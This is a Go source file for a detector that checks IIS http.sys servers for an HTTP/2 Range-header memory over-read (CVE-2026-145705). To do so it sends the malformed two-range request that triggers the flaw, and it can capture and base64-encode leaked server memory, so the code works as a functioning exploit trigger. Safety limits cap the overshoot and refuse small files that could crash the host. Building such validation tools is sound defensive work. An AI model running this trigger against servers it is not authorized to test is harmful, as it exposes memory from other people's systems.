// Package probe: network validation for CVE-2026-145705 (iis2bleed).
//
// The probe sends ONE HTTPS request over HTTP/2 with the malformed
// two-range header the bug mishandles:
//
//	Range: bytes=<size>-,<N>-
//
// where <size> is exactly the length of a target file the caller names.
// On vulnerable http.sys builds the reply is a multipart 206 whose extra
// part is malformed: a Content-Range whose end sits BELOW its start
// (http.sys prints the saturated "to EOF" length as start-1, wrapping to
// start-2), and a body that reads past the end of the cached file. A
// patched build drops the unsatisfiable range first and answers with a
// single normal 206 part.
//
// Safety rails, in code, not in a disclaimer:
//   - the target file must be at least 4096 bytes: a smaller file makes
//     the extra part small enough for the kernel copy path that can
//     bugcheck the host (0x3B);
//   - the overshoot N is capped at 2048 bytes, the window the researchers
//     allow into unidentified memory;
//   - the response body is counted, never printed, unless --show-leak.
package probe

import (
	"crypto/tls"
	"encoding/base64"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"
)

// Safety limits. MinFileBytes keeps the extra part on the locked-page send
// path; MaxOvershoot caps how far the probe lets the driver read past the
// file into whatever the cache holds.
const (
	MinFileBytes = 4096
	MaxOvershoot = 2048
	MinOvershoot = 256
)

// UserAgent self-identifies so defenders can tell their own validation
// traffic from someone else's.
const UserAgent = "iis2bleed-detector/1.1.0 (validation probe)"

// Verdicts for Report.Classification.
const (
	ClassOverRead    = "over-read observed"
	ClassPatched     = "not observed"
	ClassNoRanges    = "no range support"
	ClassHTTP1       = "http/1.1 negotiated"
	ClassRequestFail = "request failed"
	ClassRefused     = "refused"
)

// Options carries the probe invocation.
type Options struct {
	URL         string
	Overshoot   int  // N, the bytes past the file; clamped to [MinOvershoot, MaxOvershoot]
	TimeoutSec  int  // default 20
	InsecureTLS bool // default true
	ShowLeak    bool // include the extra part's body in the report
	Sweep       bool // after the first probe, retry the empirical offset ladder
}

// sweepOffsets is the empirical offset ladder from public testing of the
// bug (github.com/shamo0/CVE-2026-145705-iis2bleed-Scanner): N=0 never
// triggers, N=512 is confirmed on IIS, larger values add coverage. Every
// entry is <= MaxOvershoot, so the clamp rails stay untouched.
var sweepOffsets = []int{512, 1024, 2048}

// Part is one section of a multipart reply, or the single part of a plain
// 206. Bodies are counted (BodyBytes), not kept, unless ShowLeak is set.
type Part struct {
	ContentRangeRaw string `json:"content_range_raw,omitempty"`
	Start           *int64 `json:"start,omitempty"`
	End             *int64 `json:"end,omitempty"` // inclusive, as printed by http.sys
	Total           *int64 `json:"total,omitempty"`
	BodyBytes       int64  `json:"body_bytes"`
	EndBelowStart   bool   `json:"end_below_start"` // the malformed reply: printed end < start
	LengthPastEOF   bool   `json:"length_past_eof,omitempty"`
	BodyB64         string `json:"body_b64,omitempty"` // only with ShowLeak
}

// Report is the full probe outcome.
type Report struct {
	Target          string   `json:"target"`
	Negotiated      string   `json:"negotiated_http_version"`
	FileBytes       int64    `json:"file_bytes"`
	RangeHeader     string   `json:"range_header"`
	Status          int      `json:"response_status"`
	ContentType     string   `json:"content_type"`
	Multipart       bool     `json:"multipart"`
	TriggerOffset   int      `json:"trigger_offset,omitempty"` // sweep N that classified over-read
	Parts           []Part   `json:"parts"`
	Anomalies       []string `json:"anomalies,omitempty"`
	Warnings        []string `json:"warnings,omitempty"`
	Classification  string   `json:"classification"`
	Note            string   `json:"note,omitempty"`
	TruncatedStream bool     `json:"stream_truncated,omitempty"`
}

// RefusalError is returned when the safety rails refuse the invocation.
type RefusalError struct{ Reason string }

func (e *RefusalError) Error() string { return "probe refused: " + e.Reason }

// Client is the injectable HTTP entry point (tests pass a stub).
type fetcher interface {
	Do(req *http.Request) (*http.Response, error)
}

// Run executes the probe against Options.URL.
func Run(o Options) (*Report, error) {
	if o.URL == "" {
		return nil, errors.New("probe mode requires --url https://host/static-file")
	}
	if u, err := url.Parse(o.URL); err != nil || (u.Scheme != "https" && u.Scheme != "http") {
		return nil, errors.New("probe --url must be an absolute http(s) URL")
	}
	o.Overshoot = clamp(o.Overshoot)
	httpClient := buildClient(o.TimeoutSec, o.InsecureTLS)
	return runWithClient(o, httpClient)
}

func clamp(n int) int {
	if n <= 0 {
		n = MaxOvershoot
	}
	if n > MaxOvershoot {
		n = MaxOvershoot
	}
	if n < MinOvershoot {
		n = MinOvershoot
	}
	return n
}

func buildClient(timeoutSec int, insecureTLS bool) *http.Client {
	t := http.DefaultTransport.(*http.Transport).Clone()
	// Keep the default h2-over-TLS behaviour (ALPN), never plain h2.
	t.ForceAttemptHTTP2 = true
	if insecureTLS {
		t.TLSClientConfig = &tls.Config{InsecureSkipVerify: true}
	}
	if timeoutSec <= 0 {
		timeoutSec = 20
	}
	return &http.Client{Transport: t, Timeout: time.Duration(timeoutSec) * time.Second} //nolint:gosec // timeout is configurable
}

// runWithClient performs the three-request dance: measure, warm the cache,
// then the malformed range request. client is injectable for tests.
// runWithClient clamps the safety values itself, so the injectable path
// keeps the same rails as Run.
func runWithClient(o Options, client fetcher) (*Report, error) {
	if o.URL == "" {
		return nil, errors.New("probe requires a URL")
	}
	if u, err := url.Parse(o.URL); err != nil || (u.Scheme != "https" && u.Scheme != "http") {
		return nil, errors.New("probe --url must be an absolute http(s) URL")
	}
	o.Overshoot = clamp(o.Overshoot)
	rep := &Report{Target: o.URL}
	// 1. Measure the file. No range, no trigger, plain GET.
	first, err := client.Do(mustRequest(http.MethodGet, o.URL, ""))
	if err != nil {
		return nil, fmt.Errorf("initial GET failed: %w", err)
	}
	rep.Negotiated = protoOf(first)
	drain(first.Body)
	if first.ContentLength <= 0 {
		rep.Status = first.StatusCode
		rep.Classification = ClassRefused
		rep.Note = "target has no declared length; a probe needs a fixed-size static file"
		return rep, nil
	}
	if first.ContentLength < MinFileBytes {
		return nil, &RefusalError{Reason: fmt.Sprintf(
			"target file is %d bytes; the probe refuses files under %d because a small "+
				"extra part takes the kernel copy path that can bugcheck (BSOD) the host.",
			first.ContentLength, MinFileBytes)}
	}
	rep.FileBytes = first.ContentLength
	// 2. Warm the IIS file cache: a file is cached on its second hit.
	if second, err2 := client.Do(mustRequest(http.MethodGet, o.URL, "")); err2 == nil {
		drain(second.Body)
	}
	// 3. The malformed two-range request, then the optional offset sweep.
	rangedProbe(o, client, rep, o.Overshoot)
	sweep(o, client, rep)
	return rep, nil
}

// rangedProbe sends the malformed two-range request at offset n and fills
// rep from the reply (classification included).
func rangedProbe(o Options, client fetcher, rep *Report, n int) {
	rep.RangeHeader = fmt.Sprintf("bytes=%d-,%d-", rep.FileBytes, n)
	resp, err := client.Do(mustRequest(http.MethodGet, o.URL, rep.RangeHeader))
	if err != nil {
		rep.Status = 0
		rep.Classification = ClassRequestFail
		rep.Note = fmt.Sprintf("range request failed: %v", err)
		return
	}
	rep.Negotiated = protoOf(resp)
	rep.Status = resp.StatusCode
	rep.ContentType = resp.Header.Get("Content-Type")
	var trunc bool
	var readErr error
	rep.Parts, rep.Multipart, trunc, readErr = parseParts(resp, o.ShowLeak)
	resp.Body.Close()
	if trunc || readErr != nil {
		rep.TruncatedStream = true
		rep.Anomalies = append(rep.Anomalies,
			"response stream did not complete; a locked-page failure on uncommitted memory resets HTTP/2 streams")
	}
	for _, w := range edgeWarnings(resp) {
		rep.Warnings = append(rep.Warnings, w)
	}
	if rep.Negotiated == "HTTP/1.1" {
		rep.Classification = ClassHTTP1
		rep.Note = "HTTP/1.1 builds replies from a sibling function that drops the unsatisfiable range first; the bug needs HTTP/2 or HTTP/3. Retry against an endpoint that negotiates HTTP/2."
		return
	}
	classify(rep)
}

// sweep retries the empirical offset ladder when the first probe did not
// classify over-read. Each attempt is one malformed request with the same
// Range shape; the report records an evidence line per attempt and adopts
// the first triggering reply. Extra requests are capped at len(sweepOffsets)
// (<= 3) and stop at the first trigger.
func sweep(o Options, client fetcher, rep *Report) {
	if !o.Sweep || rep.Classification == ClassOverRead || rep.Negotiated != "HTTP/2" {
		return
	}
	for _, n := range sweepOffsets {
		if n <= 0 || n == o.Overshoot || int64(n) >= rep.FileBytes {
			continue
		}
		sub := &Report{Target: rep.Target, FileBytes: rep.FileBytes}
		rangedProbe(o, client, sub, n)
		line := fmt.Sprintf("sweep offset %d (%s): %s", n, sub.RangeHeader, sub.Classification)
		if sub.Classification != ClassOverRead {
			rep.Anomalies = append(rep.Anomalies, line)
			continue
		}
		rep.TriggerOffset = n
		rep.Anomalies = append(rep.Anomalies, line,
			fmt.Sprintf("sweep: over-read first observed at offset %d — adopting that reply as the evidence", n))
		rep.Classification = sub.Classification
		rep.RangeHeader = sub.RangeHeader
		rep.Negotiated = sub.Negotiated
		rep.Status = sub.Status
		rep.ContentType = sub.ContentType
		rep.Multipart = sub.Multipart
		rep.Parts = sub.Parts
		rep.Anomalies = append(rep.Anomalies, sub.Anomalies...)
		rep.Warnings = append(rep.Warnings, sub.Warnings...)
		if sub.TruncatedStream {
			rep.TruncatedStream = true
		}
		rep.Note = sub.Note + " (first seen with --sweep at N=" + strconv.Itoa(n) + ")"
		return
	}
}

func mustRequest(method, url, rangeHdr string) *http.Request {
	req, err := http.NewRequest(method, url, nil)
	if err != nil {
		// URL was validated by the caller; unreachable in practice.
		panic(err)
	}
	if rangeHdr != "" {
		req.Header.Set("Range", rangeHdr)
	}
	req.Header.Set("User-Agent", UserAgent)
	req.Header.Set("Accept", "*/*")
	return req
}

func protoOf(r *http.Response) string {
	if r.ProtoMajor == 2 {
		return "HTTP/2"
	}
	if r.ProtoMinor == 1 {
		return "HTTP/1.1"
	}
	return fmt.Sprintf("HTTP/%d.%d", r.ProtoMajor, r.ProtoMinor)
}

func drain(b io.ReadCloser) {
	if b == nil {
		return
	}
	io.Copy(io.Discard, b)
	b.Close()
}

// contentRangeRe parses "bytes start-end/total", the header http.sys prints
// for each multipart part (end inclusive).
var contentRangeRe = regexp.MustCompile(`(?i)^\s*bytes\s+(\d+)-(\d+|-|\*)\s*/\s*(\d+|\*)\s*$`)

// maxBodyBytes caps how much of a reply the parser keeps. Bodies are
// counted, not stored, so a larger reply is truncated and flagged.
const maxBodyBytes = 512 << 10

// parseParts splits a response body into parts. For a multipart reply it
// walks the boundary sections; for a plain 206 it extracts the single
// Content-Range header and counts the body. truncated reports a body read
// that ended in an error (an http.sys reset on uncommitted memory shows up
// here).
func parseParts(resp *http.Response, showLeak bool) (parts []Part, multipartBody bool, truncated bool, err error) {
	body, rerr := io.ReadAll(io.LimitReader(resp.Body, maxBodyBytes+1))
	if rerr != nil {
		truncated = true
	}
	if len(body) > maxBodyBytes {
		// The reader cap was hit: the reply continues past what the parser
		// will see. Without this flag a truncated multipart reply could
		// silently lose its extra part and read as "not observed".
		body = body[:maxBodyBytes]
		truncated = true
	}
	ct := resp.Header.Get("Content-Type")
	multipartBody = strings.HasPrefix(strings.ToLower(ct), "multipart/byteranges")
	if !multipartBody {
		p := Part{BodyBytes: int64(len(body))}
		if raw := resp.Header.Get("Content-Range"); raw != "" {
			p.ContentRangeRaw = raw
			fillFromRaw(&p, raw)
		}
		parts = append(parts, p)
		return parts, false, truncated, nil
	}
	boundary := boundaryOf(ct)
	if boundary == "" {
		return nil, true, truncated, fmt.Errorf("multipart reply without boundary")
	}
	sections := splitMultipart(string(body), boundary)
	for _, s := range sections {
		p := Part{}
		hdr, b := splitSection(s)
		raw := headerValue(hdr, "Content-Range")
		if raw != "" {
			p.ContentRangeRaw = raw
			fillFromRaw(&p, raw)
		}
		p.BodyBytes = int64(len(b))
		if showLeak && p.EndBelowStart {
			p.BodyB64 = base64Of(b)
		}
		parts = append(parts, p)
	}
	return parts, true, truncated, nil
}

func fillFromRaw(p *Part, raw string) {
	m := contentRangeRe.FindStringSubmatch(raw)
	if m == nil {
		return // keep the raw header as evidence even when unparseable
	}
	start, _ := strconv.ParseInt(m[1], 10, 64)
	p.Start = &start
	if m[2] == "*" {
		return
	}
	end, _ := strconv.ParseInt(m[2], 10, 64)
	p.End = &end
	if end < start {
		p.EndBelowStart = true
	}
	// The extra part is as long as a whole cache chunk: a body longer than
	// the file minus its start means bytes past the file came back.
	if p.End != nil && p.EndBelowStart {
		// http.sys printed the saturated value; the real part length is
		// whatever the wire carried.
		p.LengthPastEOF = p.BodyBytes > 0
	}
	if m[3] != "*" {
		t, _ := strconv.ParseInt(m[3], 10, 64)
		p.Total = &t
	}
}

func boundaryOf(ct string) string {
	i := strings.Index(strings.ToLower(ct), "boundary=")
	if i < 0 {
		return ""
	}
	b := strings.TrimSpace(ct[i+len("boundary="):])
	b = strings.Trim(b, `"`)
	if j := strings.IndexAny(b, ";,"); j >= 0 {
		b = strings.TrimSpace(b[:j])
	}
	return b
}

func splitMultipart(body, boundary string) []string {
	delim := "--" + boundary
	var out []string
	var cur []string
	for _, line := range strings.Split(body, "\r\n") {
		l := strings.TrimSuffix(line, "\r")
		if l == delim || strings.HasPrefix(l, delim+"--") {
			if len(cur) > 0 {
				out = append(out, strings.Join(cur, "\r\n"))
				cur = nil
			}
			continue
		}
		if l == "" && len(cur) == 0 {
			continue // leading/trailing blank lines are not sections
		}
		cur = append(cur, line)
	}
	if len(cur) > 0 {
		out = append(out, strings.Join(cur, "\r\n"))
	}
	return out
}

func splitSection(s string) (headers string, body string) {
	if i := strings.Index(s, "\r\n\r\n"); i >= 0 {
		return s[:i], s[i+4:]
	}
	if i := strings.Index(s, "\n\n"); i >= 0 {
		return s[:i], s[i+2:]
	}
	lines := strings.Split(s, "\n")
	for i, l := range lines {
		if strings.TrimSpace(l) == "" {
			return strings.Join(lines[:i], "\n"), strings.Join(lines[i+1:], "\n")
		}
	}
	return s, ""
}

func headerValue(headers, name string) string {
	for _, l := range strings.Split(headers, "\n") {
		i := strings.Index(l, ":")
		if i < 0 {
			continue
		}
		if strings.EqualFold(strings.TrimSpace(l[:i]), name) {
			return strings.TrimSpace(l[i+1:])
		}
	}
	return ""
}

// classify inspects the parsed reply and sets Classification + Anomalies.
// Single place, unit-tested.
func classify(rep *Report) {
	malformed := 0
	var anomalies []string
	for i, p := range rep.Parts {
		if p.EndBelowStart {
			malformed++
			anomalies = append(anomalies, fmt.Sprintf(
				"part %d carries the malformed header %q (printed end below start — the saturated to-EOF length wrapped)",
				i+1, p.ContentRangeRaw))
		}
	}
	if rep.Status == 206 && rep.Multipart && (malformed > 0 || len(rep.Parts) > 1) {
		if malformed == 0 {
			anomalies = append(anomalies, fmt.Sprintf(
				"multipart reply with %d parts for a request whose only satisfiable range is one — the reply carries bytes no adjusted range list asks for", len(rep.Parts)))
		}
		rep.Classification = ClassOverRead
		rep.Anomalies = anomalies
		rep.Note = "the reply shape is the CVE-2026-145705 signature: an extra part that starts at the requested offset and reads past the end of the cached file. Patched builds answer the same request with a single normal 206 part."
		return
	}
	if rep.Status == 206 && len(rep.Parts) == 1 {
		p := rep.Parts[0]
		rep.Classification = ClassPatched
		if p.ContentRangeRaw != "" {
			rep.Note = "single satisfiable range answered normally: " + p.ContentRangeRaw +
				". This is what a build with the fix returns; the probe cannot prove the patch, only the absence of the over-read for this request shape."
		} else {
			rep.Note = "single normal 206 without a Content-Range header. Behavior is consistent with a build that drops the unsatisfiable range; verify the patch on the host."
		}
		return
	}
	if rep.Status == http.StatusOK {
		rep.Classification = ClassNoRanges
		rep.Note = "the server answered 200 for a ranged request: range processing is off or an edge proxy stripped the header. The bug needs the driver to process ranges."
		return
	}
	if rep.Status == 416 {
		rep.Classification = ClassNoRanges
		rep.Note = "416 range not satisfiable: the server rejected the ranges instead of building the reply from a stale count."
		return
	}
	rep.Classification = ClassNoRanges
	rep.Note = fmt.Sprintf("status %d does not match the over-read reply shape; inconclusive for this endpoint.", rep.Status)
}

// Summary renders one part's evidence line for the text report.
func (p Part) Summary() string {
	declared := p.ContentRangeRaw
	if declared == "" {
		declared = "(no Content-Range)"
	}
	flags := ""
	if p.EndBelowStart {
		flags += " END<START"
	}
	if p.LengthPastEOF {
		flags += " PAST-EOF"
	}
	return fmt.Sprintf("%s body=%d bytes%s", declared, p.BodyBytes, flags)
}

// base64Of encodes a part body when the caller asked to keep the evidence.
func base64Of(b string) string { return base64.StdEncoding.EncodeToString([]byte(b)) }

// edgeWarnings flags likely-edge answers so a green result is not credited
// to the origin.
func edgeWarnings(resp *http.Response) []string {
	var w []string
	if v := resp.Header.Get("Server"); v != "" {
		for _, e := range []string{"cloudflare", "akamai", "fastly", "amazon", "vercel", "envoy"} {
			if strings.Contains(strings.ToLower(v), e) {
				w = append(w, fmt.Sprintf("Server header says %q: the probe may have tested an edge layer, not the http.sys origin; re-test the host directly.", v))
				break
			}
		}
	}
	if resp.Header.Get("Cf-Ray") != "" || resp.Header.Get("X-Served-By") != "" || resp.Header.Get("X-Cache") != "" {
		w = append(w, "CDN/cache markers on the reply: probe the origin host directly; a proxy that speaks HTTP/1.1 to the origin masks the bug.")
	}
	return w
}
